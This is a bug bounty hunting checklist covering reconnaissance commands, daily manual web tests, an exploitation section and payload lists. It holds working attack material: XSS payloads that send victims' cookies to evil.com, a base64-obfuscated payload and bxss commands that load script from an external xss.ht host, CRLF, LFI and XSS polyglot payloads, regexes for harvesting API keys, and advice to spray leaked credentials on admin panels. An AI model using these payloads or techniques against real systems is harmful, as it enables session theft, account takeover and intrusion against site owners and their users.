# ———————————————
# ———| Recon |———
# ———————————————

$ One Project Per Week

**Activate your Hacker Mind**

01. 	Create a separate folder for target (for e.g Google)
02. 	Enumerate all the subdomains using all the subdomain enumeration tools
03. 	Check the subdomains.txt manually for false positive subdomains
04. 	run httpx against all the subdomains for appending protocol (for e.g cat subdomains.txt | sort -u | httpx | tee -a httpx_subdomains.txt )
05. 	Filter all the subdomains with httx by using sepated text file according to response code (for e.g cat subdomains.txt | sort -u | httpx -mc 200 | tee -a 200.txt )
06.	Create a non http/https protocol 200 subdomains list (for e.g cat subdomains.txt |sort -u | httpx -mc 200 | dnsx | tee -a 200-nonhttps.txt
07.	Create a non http/https protocol 403 subdomains list (for e.g cat subdomains.txt |sort -u | httpx -mc 403 | dnsx | tee -a 403-nonhttps.txt
08. 	Run GF for interesting subdomains (for e.g cat subdomains.txt | gf interestingsubs | tee -a interesting_subdomains.txt )
09. 	Run waybackurls on all the 200,403,302,500 subdomains (for e.g cat 200.txt | sort -u | waybackurls | tee -a 200_wayback.txt )
10. 	Run gf interestingEXT on all waybackurls results [200 OK] (for e.g cat 200_wayback.txt | sort -u | gf interestingEXT | tee -a Interesting_Extensions.txt
11. 	Run dirsearch on 200.txt and 403.txt (for e.g python3 Bug_Hunting/dirsearch/dirsearch.py -w Wordlists/dicc.txt -l 200.txt --max-rate=30 -i 200,403,302 -o 200_content_D.txt --format=simple )
12. 	Run gf potential on 200_wayback.txt (for e.g cat 200_wayback.txt | sort -u | gf potential | tee -a potential_200.txt )
13.	Create a another folder named Javascript_files
14.	Run getJS to download all the Javascript files of target (for e.g cat 200.txt | getJS --complete --resolve | xargs wget) 
15.	run the following GF commands
	•	cat * | gf firebase_secrets | tee -a ../GF/firebase.txt
	•	cat * | gf ip | tee -a ../GF/IP.txt
	•	cat * | gf urls | tee -a ../GF/urls.txt
	•	cat * | gf auth | tee -a ../GF/auth.txt
	•	cat * | gf asymmetric-keys_secrets | tee -a ../GF/asymmetric-keys_secrets.txt
	•	cat * | gf aws-keys | tee ../GF/aws-keys.txt
	•	cat * | gf aws-keys_secrets | tee ../GF/aws-keys_secrets.txt
	•	cat * | gf aws-s3_secrets | tee ../GF/aws-s3_secrets.txt
	•	cat * | gf base64 | tee ../GF/base64.txt
	•	cat * | gf slack-token_secrets | tee ../GF/slack-token_secrets.txt
	•	cat * | gf slack-webhook_secrets | tee ../GF/slack-webhook_secrets.txt
	•	cat * | gf s3-buckets | tee ../GF/s3-buckets.txt
	•	cat * | gf twitter-token_secrets | tee ../GF/twitter-token_secrets.txt
	•	cat * | gf google-oauth_secrets | tee ../GF/google-oauth_secrets.txt
	•	cat * | gf google-token_secrets | tee ../GF/google-token_secrets.txt
16.	resolve IP addresses from host (for e.g dnsx --silent -l subdomains.txt  -resp -o dns.txt) and (for e.g cat dns.txt | awk '{print $2}' | tr -d "[]" >> ip_only.txt )
17.	run nslookup command on 403 subdomains to bypass the forbidden by CNAME (for e.g cat 403-nonhttps.txt | nslookup | tee -a Nslookup.txt )
18.	run passive portscan on ip_only.txt (for e.g time nrich ip_only.txt |  tee passive_portscan.txt )
19.	run naabu on non http/https subdomains (for e.g naabu -l 200-nonhttps.txt -port 21-65535 -o portscan_naabu.txt -retries 1 -ec -rate 200)
20.	run nuclei low severity scan (for e.g nuclei -l 200.txt -s low -o low_nuclei.txt -rl 200 )
21.	Search shodan (for e.g ssl.cert.subject.CN:"google.com") and (for e.g ssl:"Google Inc" )
22.	Run gf redirect for openredict parameters (for e.g cat 200_wayback.txt | gf redirect | sort | uro | tee -a Open_redirect.txt )
23.	Run CVE based nuclei scanning (for e.g nuclei -l 200.txt -t ~/nuclei-templates/cves -rl 200 -o CVE-nuclei.txt
24.	Do favicon analysis with favfreak (for e.g cat 200.txt | python3 ../../FavFreak/favfreak.py -o favicon.txt)
25.	Run dirsearch acording to technology (for e.g php) (for e.g python3 Bug_Hunting/dirsearch/dirsearch.py -w Wordlists/php.txt -l 200.txt --max-rate=40 -o 200_content_D_PHP.txt --format=simple)
26.	Run Gowitness to screenshot the subdomains (for e.g gowitness file -f 200.txt )
27.	Run whatweb for banner grabing and version gathering (for e.g whatweb --input-file=200.txt)
28.	Recon using google dorks (for e.g **site:*.*.cam.ac.uk intitle:"index.of"** and **site:*.*.gov.lv "non-disclosure agreement" ext:pdf**)
29.	Recon on github using https://vsec7.github.io
30.	Run Subdomain bruteforcing using all.txt and 
31.	Use Gdorklinks.sh to generate github dorks urls for github recon (for e.g bash Gdorklinks.sh Apple) and then (copy the all links and mass-paste in browser)
32.	Filter out the subdomains which uses outh, login and Register fuctionality (for e.g Create outh.txt)
33.	Go through the 200.txt subdomains of target application manually by burp proxy
34.	Notedown the grafana, jira, BigIp, Jfrog, Sharepoint, Zendesk, Slack, firebase, , Gitlab, Elastic, apache CounchDB, Kibana, ngnix, apache, solr, VPN, VMWARE, Docker, MongoDb,VNC and search for their exploits (for e.g F5 BIgIP is sometimes vulnerable to RCE/LFI (CVE-2020-5902) )
35.	Create a separeted list of sensitive endpoints (for e.g password reset, signup, confirmation page, login, dashboard, or any hidden endpoint >> endpoints.txt )
36.	Recon on censys, then make another text file containing all the IPs along with open ports ( for e.g nano Censys_data.txt )
37.	Run nmap on shodan/censys collected ngnix/apache and other pages (for e.g nmap -sV 
38. Gather parametes using paramspider and Arjun to test for multiple vulnerabilities. (for e.g echo google.com | paramspider)
39. Enumerate Cloud resources via cloud_enum tool
40. Crawl target using Katana
41. Find links using wolfsource

# |——————————————————————————|
# |——— Testing (AUTOMATED)———|
# |——————————————————————————|

01.	Run Subzy on httpx_subdomains.txt for subdomain takeover (for e.g subzy -targets httpx_subdomains.txt --hide_fails | tee -a subdomain_takeover.txt)
	OR
	Run nuclei subdomains takeover templates on httpx_subdomains for takeover (for e.g cat httpx_subdomains.txt | nuclei -t ~/nuclei-templates/takeovers )
02.	Run Clickjack.sh on alive.txt for ClickJacking (for e.g bash clickjack.sh)
03.	Run Corsy on 200.txt and endpoint.txt
04.	Run Nuclei to find config,file,api (for e.g nuclei -l 200.txt -t ~/nuclei-templates/exposure/ -rl 200 -o exposures.txt)
05. Run 4-zero-3 tool on 403 subdomains or files


# |——————————————————————————|
# |———| Testing (Manual) |———| #### GUIDE : https://book.hacktricks.xyz , https://kathan19.gitbook.io , https://github.com/daffainfo/AllAboutBugBounty
# |——————————————————————————|

https://apexvicky.medium.com/bug-bounty-methodology-web-vulnerabilities-checklist-86175dd29987
z
*Day 01.

[01].	Try to put **Blind SQL Injection** payloads in user-agent (for e.g Use Burp intruder and check the every millisecond according to payload)
[02].	Try to put **Blind XSS Injection** payloads in user-agent (for e.g Use Burp intruder Or match and replace)
[03].	Check for **oauth misconfiguration** and other authorization based attacks on outh.txt subdomains (guide : https://github.com/HolyBugx/HolyTips/blob/main/Checklist/OAuth.md)
[04].	Try to **bypass authentication On admin login** or any internal login panel (for e.g Use burp's intruder; using sqli_bypass.txt)
[05].	Run **CVE-2018-15473** nuclei template on alive.txt (for e.g nuclei -l alive.txt -t ~/nuclei-templates/cves/2018/CVE-2018-15473.yaml -o CVE-2018.txt)
[06].	Spider the target through burp suite or manually, then search for secrets using **God_regex.txt** in burp suite (H4x0r-df)
[07]. Test for **SPF/DMARC misconfiguration** (mxtoolbox.com https://www.kitterman.com/spf/validate.html, https://mxtoolbox.com/)
[08]. Check for **Subdomain Takeover** Vulnerability
[09]. Test for **Signup feature Vulnerabilities** (guide : https://book.hacktricks.xyz/ , Sm4rty_ 's mindmap)
[10]. Test for **LOGIN features vulnerabilities**
[11]. **Application level Denial Of Services** on name/Password/username fields
[12]. check for **Wordpress Based Vulnerabilities** (For e.g wp-cron.php, wp-json, and wordpress leak [wpscan] )
[13]. Check for **rate limit to account takeover**
[14]. check for **rate limit bypass**
[15]. Check if target is protected under **cloudflare**, If yes, then try for **Insecure Design** (See Bugxploit video)
[16]. Check for **External service intraction** (PUT burpcollaborator in email)
[17]. Test for **tabnabbing** (opener.location="https://google.com") https://owasp.org/www-community/attacks/Reverse_Tabnabbing
[18]. Find **Reflected paramters** for XSS testing (for e.g '';!--"<krishna>=&{()})   )
[19]. Test for **Intercom Misconfiguration** (for e.g. Intercom('boot', {email: 'support@honeycomb.io'});)
[20]. Fuzz for JIRA/ATLASSIAN BUGS (for e.g, SIGNUP FEATURE ENABLED)
[21]. Test for **BlindSQL injection** in every possible input with every possible payload
[22]. Check for **password reset link leakage via referar header** (video: https://www.youtube.com/watch?v=twJxhRrByBo)
[23]. Evaluate CSP using https://csp-evaluator.withgoogle.com/
[24]. Hunt for **admin panel** access
			Techniques:
				- Response Manipulation (Enter wrong credentials and manipulate the reponse).
				- Read all JS files manually for endpoints and passwords.
				- Doing github recon on target (for 2-3 days).
				- Scan all ports for admin panels and try to bypass it using default credentials and SQL I bypasses (Use intruder) on server side admin portals.
				- Do directory fuzzing on admin panel.
				- Add fobidden bypass headers like: X-Forwarded-For: 127.0.0.1 or 192.168.0.0-192.168.255.255 in every forbidden request to server side admin portals.
				- In case of HTTP basic authentication, Change request method from GET to HEAD or POST,TEST. And enumerate the .htpasswd file on target site.
				- Check for open JIRA, and try to enumerate everything in it. maybe you find a credentials. (try on jira.target.com and target.atlassian.com (Fuzz using permutation for atlassian.com)).
				- Extract usernames and password from dehashed and create a wordlist. and spray that wordlist on target's all admin panels.
				- Add match and replace rule in burp suite for user-agent header as bind Xss payload. and paste blind XSS payload in every input fields like feedback, ticket, headers, Password, Username, name, profile photo,etc.
				- Try blind XSS payload in host header
				- Add X-Original-URL: admin if /admin is forbidden

[25]. Check for broken link hijacking using blc tool --> blc https://target.com -ro
[26]. Test for graphql Interospection queries
[27]. Do directory fuzzing on shodan found IP.
[28]. Run Blind XSS profile of burp bounty pro in burpsuite
[29]. Do fuzzing using intruderpayload/fuzzlist/*.txt

[!] For blind XSS you can use the gospider to proxy the traffic to burpsuite and match and replace rule enabled in burp.




1. Recon = Found log file: web/path/wget-log
2. Found Server IP in the logs file
3. Tested Server IP & Found .git dir: wget -m -I .git web/.git/
4. git status & found backup zip file
5. While reading files found: app/file.php disclosing SSH root Credentials
6. RCE


*Day 02.

[01].	Try **CRLF** injection on password reset page (for e.g get /forgotpassword/%0d%0aSet-cookie: kr1shna )
[02].	Try **Insecure Direct Object Reference** on profile url's and id or numeric parameter 
[03].	Check **Cross Site Request Forgery** on sensitive endpoints and all funcnality (GET And POST based)
[04].	Test for **parameter tempering** { in E-Commerce target }
[05].	Test for **HTML Injection** (GET or POST based)
[06].	Hunt for **Command Execution** [Burp Suite , Delimeter-list.txt , cmd.txt]
[07].	Hunt for **Password reset Vulnerabilties** (try for Account takeovers)
[08].	Test for **OTP bypass**
[09].	Hunt for **Gitlab Misconfiguration** (for e.g /api/v4/users/1 ,  ) 
[10].	Test for **CRLF Injection** (for e.g /%0D%0A%20Set-Cookie:whoami=kr1shna4garwal)
[11].	Check for **Remote code execution** via file upload
[12].	Test for **open SMTP server** on port 25,587
[13].	check for **dangling DNS records** (dig +short target.xyz)


*Day 03.

[01].	Test for **file upload vulnerability** on upload functionality (guide: )
[02].	Test for **Cross Site Scripting** (for e.g crawl and then check all the reflected parameters then check for XSS)
[03].	Test for **Cross Site Scripting** in reflected header (for e.g if referrer header is reflecting the value in response; then check for XSS)
[04].	Test for **Cross Site Scripting** Via file upload (same steps as Day 03:02)
[05].	Test for **Cross Site Scipting** through RFI (Check if application is loading some files from another Url)

*Day 04.

[01].	Test for **Host header injection** (for e.g Hunt on 2xx and 3xx status code; change Host to bing.com and add X-Forwarded-Host: target.com; change it in vise versa) {Url redirection, cache poisoning, XSS, password reset poisoning}
[02].	Test for **Url redirection** (through get parameter and path fragmentation [Path-frag.txt]) {Tool: Burpsuite : Path-frag.txt}
[03].	Hunt for **Local file inclusion** (for e.g Check for parameter and / url based LFI)
[04].	Hunt for **Remote file inclusion** (for e.g check if application is loading some files from external source {page=login})
[05].	Test for **Origin IP** leads to WAF invasion using Censys
[06].	Hunt for **Cookie Bomb** Vulnerability
[07].	Test for **Lack of Origin check leads to Cross-Site Websocket Hijacking (CSWSH)** (report: https://hackerone.com/reports/535436)
[09].	Test for **Drupal Username enumeration via /user/84894** (video: https://www.youtube.com/watch?v=hl6qJc0GvLc)
[10].	Check for **Drupal Username enumeration via /jsonapi/user/user**
[11].	Test for **Account takeover Via Reset password OTP bruteforce** (video: https://www.youtube.com/watch?v=vtldD9eCUbo)


*Day 05.

[01]. Check for **insecure CORS**
[02]. Check for **Server Side Request forgery**
[03]. Hunt for **Critical files leak** Using dirseach or FFUF on all the subdomains.
[04]. Hunt for **SQL Injection** (GET POST and cookie based - site:government.nl inurl:login | inurl:signin | intitle:Login | intitle:"sign in" | inurl:auth )
[05]. hunt for **Jira, Grafana, BIG-IP and others vulnerabilities**
[06]. Hunt for **HTTP Request Smuggling**
[07]. Try to **bypass Catpcha**

*Day 06.

[01]. Check for **Cache poisoning Vulnerability**
[02]. Test for **Server site template injection**
[03]. Hunt for **Low hanging Fruits**
[04]. Check for **account lockout via multiple trials** on login page
[05]. Test for **race condition** on account creation, like, comment and other features
[06]. Test for **Parameter Pollution** Vulnerability
[07]. Test for **Session Management** Bugs
[08]. Check for **Password reset token leak** in third party
[09]. Check /install/database.sql

Special Additional:
[1]. For **Blind XSS**; run this command in background when start hunting manually
[-] cat alive.txt | gau | bxss -payload ''"></title><textarea></script></style></noscript><script src=https://kr1shna4garwal.xss.ht></script>' -header "X-Forwarded-For"
[-] cat alive.txt | gau | bxss -payload '"><script src=https://kr1shna4garwal.xss.ht></script>' -parameters

### API Penetration Testing Checklists

[-]
[-]




# —————————————————————————————————————————
# ————|Exploitation [Imapact Booster]|—————
# —————————————————————————————————————————

[*]: **Use burp collaborator instead of evil.com**

[01]. Cross Site Scripting : 
						URL Redirection : for e.g <script>document.location.href="http://evil.com"</script>
						Phishing : for e.g <iframe src="http://evil.com" height="100%" width="100%"></iframe>
						Cookie Stealing: for e.g <script>document.location.href="http://evil.com"+document.cookie</script>
						<script>document.write('<img src="https://evil.com/?c='%2bdocument.cookie'" />');</script>
[02]. HTML Injection : 
						Redirection : <A href="evil.com">Kr1shna</A>
						DOM LOAD : HTMLI-DOM.html
[03]. Local File Inclusion : 
						RCE : Use LFISUITE's auto-hack module
[04]. SPF Misconfiguration :
						Mail Forge : https://anonymousemail.me
[05]. Server Site Request Forgery :
						Internal file read : file:///idnf [Use burp intruder]
						Internal Port Scanning : http://localhost:21
[06]. Open SMTP server 	: Reference- https://cyberguy0xd1.medium.com/how-i-hacked-bbc-mail-servers-e61bb6faed2d
						commands to exploit:
											telnet target.xyz 25

# ————————————————————
# ——— Useful Regex ———
# ————————————————————
• IP ADDRESS → \b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b

• API KEYS   → [0-9]+-[0-9A-Za-z_]{32}\.apps\.googleusercontent\.com|[0-9a-f]{32}-us[0-9]{1,2}|[1-9][0-9]+-[0-9a-zA-Z]{40}|6L[0-9A-Za-z-_]{38}|AC[a-zA-Z0-9_\-]{32}|access_token\$production\$[0-9a-z]{16}\$[0-9a-f]{32}|AIza[0-9A-Za-z-_]{35}|AIza[0-9A-Za-z\-_]{35}|AKIA[0-9A-Z]{16}|amzn\.mws\.[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}|AP[a-zA-Z0-9_\-]{32}|api[key|\s*]+[a-zA-Z0-9_\-]+|[a-zA-Z0-9_-]*:[a-zA-Z0-9_\-]+@github\.com*|\b[A-F0-9]{64}\b|\bAK[0-9A-Z]{18}\b|basic [a-zA-Z0-9_\-:\.]+|bearer [a-zA-Z0-9_\-\.]+|-----BEGIN PRIVATE KEY-----[a-zA-Z0-9\S]{100,}-----END PRIVATE KEY-----|-----BEGIN RSA PRIVATE KEY-----[a-zA-Z0-9\S]{100,}-----END RSA PRIVATE KEY-----|EAACEdEose0cBA[0-9A-Za-z]+|eyJ[a-zA-Z0-9]{10,}\.eyJ[a-zA-Z0-9]{10,}\.[a-zA-Z0-9_-]{10,}|[f|F][a|A][c|C][e|E][b|B][o|O][o|O][k|K].{0,30}['\"\s][0-9a-f]{32}['\"\s]|[h|H][e|E][r|R][o|O][k|K][u|U].{0,30}[0-9A-F]{8}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{12}|((?:ht|f|sm)tps?:\/\/[^:/?#\[\]@""<>{}|\\^``\s]+:)[^:/?#\[\]@""<>{}|\\^``\s]+@|https://hooks.slack.com/services/T[a-zA-Z0-9_]{8}/B[a-zA-Z0-9_]{8}/[a-zA-Z0-9_]{24}|(https?:\/\/)(?:v1\.)?[a-f0-9]{40}((?::x-oauth-basic)?@)|key-[0-9a-zA-Z]{32}|rk_live_[0-9a-zA-Z]{24}|s3\.amazonaws.com[/]+|[a-zA-Z0-9_-]*\.s3\.amazonaws.com|SK[0-9a-fA-F]{32}|sk_live_[0-9a-z]{32}|sk_live_[0-9a-zA-Z]{24}|sq0atp-[0-9A-Za-z\-_]{22}|sq0csp-[ 0-9A-Za-z\-_]{43}|sq0csp-[0-9A-Za-z\-_]{43}|sqOatp-[0-9A-Za-z\-_]{22}|[t|T][w|W][i|I][t|T][t|T][e|E][r|R].{0,30}['\"\s][0-9a-zA-Z]{35,44}['\"\s]|(xox[p|b|o|a]-[0-9]{12}-[0-9]{12}-[0-9]{12}-[a-z0-9]{32})|ya29\.[0-9A-Za-z\-_]+

• ENDPOINT EXTRACTOR → (?:"|')(((?:[a-zA-Z]{1,10}://|//)[^"'/]{1,}\.[a-zA-Z]{2,}[^"']{0,})|((?:/|\.\./|\./)[^"'><,;|*()(%%$^/\\\[\]][^"'><,;|()]{1,})|([a-zA-Z0-9_\-/]{1,}/[a-zA-Z0-9_\-/]{1,}\.(?:[a-zA-Z]{1,4}|action)(?:[\?|/][^"|']{0,}|))|([a-zA-Z0-9_\-]{1,}\.(?:php|asp|aspx|jsp|json|action|html|js|txt|xml)(?:\?[^"|^']{0,}|)))(?:"|')

• BUFFEROVER FLOW  → stack smashing detected |Backtrace|Memory map

• CRLF INJECTION  → (?m)^Set-Cookie: crlf=injection

• ERRORS AND VULNERABILITIES  →	injectx|stack smashing detected|Backtrace|Memory map|500 Internal Server Error|Set-Cookie:\scrlf=injection|java\.io\.FileNotFoundException|java\.lang\.Exception|java\.lang\.IllegalArgumentException|java\.net\.MalformedURLException|Warning: include\(|Warning: unlink\(|for inclusion \(include_path=|fread\(|Failed opening required|Warning: file_get_contents\(|Fatal error: require_once\(|Warning: file_exists\(|root:|(uid|gid|groups)=\d+|bytes from \b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b|Configuration File \(php\.ini\) Path |vulnerable 10|Trying \b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b|\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b\s+localhost|BROADCAST,MULTICAST|drwxr-xr|Active Internet connections|Syntax error|sh:|Average Speed   Time|dir: cannot access|<script>alert\(1\)</script>|drwxrwxr|GNU/Linux|(Exception (condition )?\d+\. Transaction rollback|com\.frontbase\.jdbc|org\.h2\.jdbc|Unexpected end of command in statement \["|Unexpected token.*?in statement \[|org\.hsqldb\.jdbc|CLI Driver.*?DB2|DB2 SQL error|\bdb2_\w+\(|SQLSTATE.+SQLCODE|com\.ibm\.db2\.jcc|Zend_Db_(Adapter|Statement)_Db2_Exception|Pdo[./_\\]Ibm|DB2Exception|Warning.*?\Wifx_|Exception.*?Informix|Informix ODBC Driver|ODBC Informix driver|com\.informix\.jdbc|weblogic\.jdbc\.informix|Pdo[./_\\]Informix|IfxException|Warning.*?\Wingres_|Ingres SQLSTATE|Ingres\W.*?Driver|com\.ingres\.gcf\.jdbc|Dynamic SQL Error|Warning.*?\Wibase_|org\.firebirdsql\.jdbc|Pdo[./_\\]Firebird|Microsoft Access (\d+ )?Driver|JET Database Engine|Access Database Engine|ODBC Microsoft Access|Syntax error \(missing operator\) in query expression|Driver.*? SQL[\-\_\ ]*Server|OLE DB.*? SQL Server|\bSQL Server[^&lt;&quot;]+Driver|Warning.*?\W(mssql|sqlsrv)_|\bSQL Server[^&lt;&quot;]+[0-9a-fA-F]{8}|System\.Data\.SqlClient\.SqlException|(?s)Exception.*?\bRoadhouse\.Cms\.|Microsoft SQL Native Client error '[0-9a-fA-F]{8}|\[SQL Server\]|ODBC SQL Server Driver|ODBC Driver \d+ for SQL Server|SQLServer JDBC Driver|com\.jnetdirect\.jsql|macromedia\.jdbc\.sqlserver|Zend_Db_(Adapter|Statement)_Sqlsrv_Exception|com\.microsoft\.sqlserver\.jdbc|Pdo[./_\\](Mssql|SqlSrv)|SQL(Srv|Server)Exception|SQL syntax.*?MySQL|Warning.*?\Wmysqli?_|MySQLSyntaxErrorException|valid MySQL result|check the manual that corresponds to your (MySQL|MariaDB) server version|Unknown column '[^ ]+' in 'field list'|MySqlClient\.|com\.mysql\.jdbc|Zend_Db_(Adapter|Statement)_Mysqli_Exception|Pdo[./_\\]Mysql|MySqlException|\bORA-\d{5}|Oracle error|Oracle.*?Driver|Warning.*?\W(oci|ora)_|quoted string not properly terminated|SQL command not properly ended|macromedia\.jdbc\.oracle|oracle\.jdbc|Zend_Db_(Adapter|Statement)_Oracle_Exception|Pdo[./_\\](Oracle|OCI)|OracleException|PostgreSQL.*?ERROR|Warning.*?\Wpg_|valid PostgreSQL result|Npgsql\.|PG::SyntaxError:|org\.postgresql\.util\.PSQLException|ERROR:\s\ssyntax error at or near|ERROR: parser: parse error at or near|PostgreSQL query failed|org\.postgresql\.jdbc|Pdo[./_\\]Pgsql|PSQLException|SQL error.*?POS([0-9]+)|Warning.*?\Wmaxdb_|DriverSapDB|com\.sap\.dbtech\.jdbc|SQLite/JDBCDriver|SQLite\.Exception|(Microsoft|System)\.Data\.SQLite\.SQLiteException|Warning.*?\W(sqlite_|SQLite3::)|\[SQLITE_ERROR\]|SQLite error \d+:|sqlite3.OperationalError:|SQLite3::SQLException|org\.sqlite\.JDBC|Pdo[./_\\]Sqlite|SQLiteException|Warning.*?\Wsybase_|Sybase message|Sybase.*?Server message|SybSQLException|Sybase\.Data\.AseClient|com\.sybase\.jdbc)|System\.Xml\.XPath\.XPathException|MS\.Internal\.Xml|Unknown error in XPath|org\.apache\.xpath\.XPath|A closing bracket expected in|An operand in Union Expression does not produce a node-set|Cannot convert expression to a number|Document Axis does not allow any context Location Steps|Empty Path Expression|DOMXPath|Empty Relative Location Path|Empty Union Expression|Expected \'\)\' in|Expected node test or name specification after axis operator|Incompatible XPath key|Incorrect Variable Binding|libxml2 library function failed|libxml2|Invalid predicate|Invalid expression|xmlsec library function|xmlsec|error \'80004005\'|A document must contain exactly one root element|<font face="Arial" size=2>Expression must evaluate to a node-set|Expected token ']'|<p>msxml4\.dll<\/font>|<p>msxml3\.dll<\/font>|4005 Notes error: Query is not understandable|SimpleXMLElement::xpath|xmlXPathEval:|simplexml_load_string|parser error :|An error occured!|xmlParseEntityDecl|simplexml_load_string|xmlParseInternalSubset|DOCTYPE improperly terminated|Start tag expected|No declaration for attribute|No dec

• XPATH INJECTION  → System\.Xml\.XPath\.XPathException|MS\.Internal\.Xml|Unknown error in XPath|org\.apache\.xpath\.XPath|A closing bracket expected in|An operand in Union Expression does not produce a node-set|Cannot convert expression to a number|Document Axis does not allow any context Location Steps|Empty Path Expression|DOMXPath|Empty Relative Location Path|Empty Union Expression|Expected \'\)\' in|Expected node test or name specification after axis operator|Incompatible XPath key|Incorrect Variable Binding|libxml2 library function failed|libxml2|Invalid predicate|Invalid expression|xmlsec library function|xmlsec|error \'80004005\'|A document must contain exactly one root element|<font face="Arial" size=2>Expression must evaluate to a node-set|Expected token ']'|<p>msxml4\.dll<\/font>|<p>msxml3\.dll<\/font>|4005 Notes error: Query is not understandable|SimpleXMLElement::xpath|xmlXPathEval:

• XXE INJECTION  → simplexml_load_string|parser error :|An error occured!|xmlParseEntityDecl|simplexml_load_string|xmlParseInternalSubset|DOCTYPE improperly terminated|Start tag expected|No declaration for attribute|No declaration for element|failed to load external entity|Start tag expected|Invalid URI: file:\/\/\/|Malformed declaration expecting version|Unicode strings with encoding|must be well-formed|Content is not allowed in prolog|org.xml.sax|SAXParseException|com

# ———————————————————
# ————— PAYLOADS ————
# ———————————————————

LFI:-
Double encoding: ..%252f..%252f..%252fetc/passwd


XSS POLYGOTS:-

%3C!%27/*!%22/*!\%27/*\%22/* — !%3E%3C/Title/%3C/script/%3E%3CInput%20Type=Text%20Style=position:fixed;top:0;left:0;font-size:999px%20*/;%20Onmouseenter=confirm`1`%20//%3E#

<!'/*!”/*!\'/*\"/* — !></Title/</script/><Input Type=Text Style=position:fixed;top:0;left:0;font-size:999px */; Onmouseenter=confirm`1` //>#

jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/ — !>\x3csVg/<sVg/oNloAd=alert()//>\x3e

">><marquee><img src=x onerror=confirm(1)></marquee>” ></plaintext\></|\><plaintext/onmouseover=prompt(1) ><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>’ →” >
"></script><script>alert(1)</script>”><img/id="confirm&lpar; 1)"/alt="/"src="/"onerror=eval(id&%23x29;>'">"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8va3Ixc2huYTRnYXJ3YWwueHNzLmh0Ijtkb2N1bWVudC5ib2R5LmFwcGVuZENoaWxkKGEpOw== onerror=eval(atob(this.id))>

" onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)//

';alert(String.fromCharCode(88,83,83))//';alert(String. fromCharCode(88,83,83))//";alert(String.fromCharCode (88,83,83))//";alert(String.fromCharCode(88,83,83))// →</SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83)) </SCRIPT>

CRLF INJECTION:-

/%%0a0aSet-Cookie:crlf=injection
/%0aSet-Cookie:crlf=injection
/%0d%0aSet-Cookie:crlf=injection
/%0dSet-Cookie:crlf=injection
/%23%0aSet-Cookie:crlf=injection
/%23%0d%0aSet-Cookie:crlf=injection
/%23%0dSet-Cookie:crlf=injection
/%25%30%61Set-Cookie:crlf=injection
/%25%30aSet-Cookie:crlf=injection
/%250aSet-Cookie:crlf=injection
/%25250aSet-Cookie:crlf=injection
/%2e%2e%2f%0d%0aSet-Cookie:crlf=injection
/%2f%2e%2e%0d%0aSet-Cookie:crlf=injection
/%2F..%0d%0aSet-Cookie:crlf=injection
/%3f%0d%0aSet-Cookie:crlf=injection
/%3f%0dSet-Cookie:crlf=injection
/%u000aSet-Cookie:crlf=injection

INTERCOM WIDGET MISCONF:-

Intercom('boot', {email: 'support@hackerone.com'});

XPATH INJECTION:-

d'z"0
<!--"



----!-->
# ————————————————————
# ———— Reporting —————
# ————————————————————

•	[Report Templates]	https://workbook.securityboat.in/bug-bounty-templates
•	[Report Templates]	Mail 
•	[Report Templates]	Hackerone reports
•	[Report Templates]	Medium writeups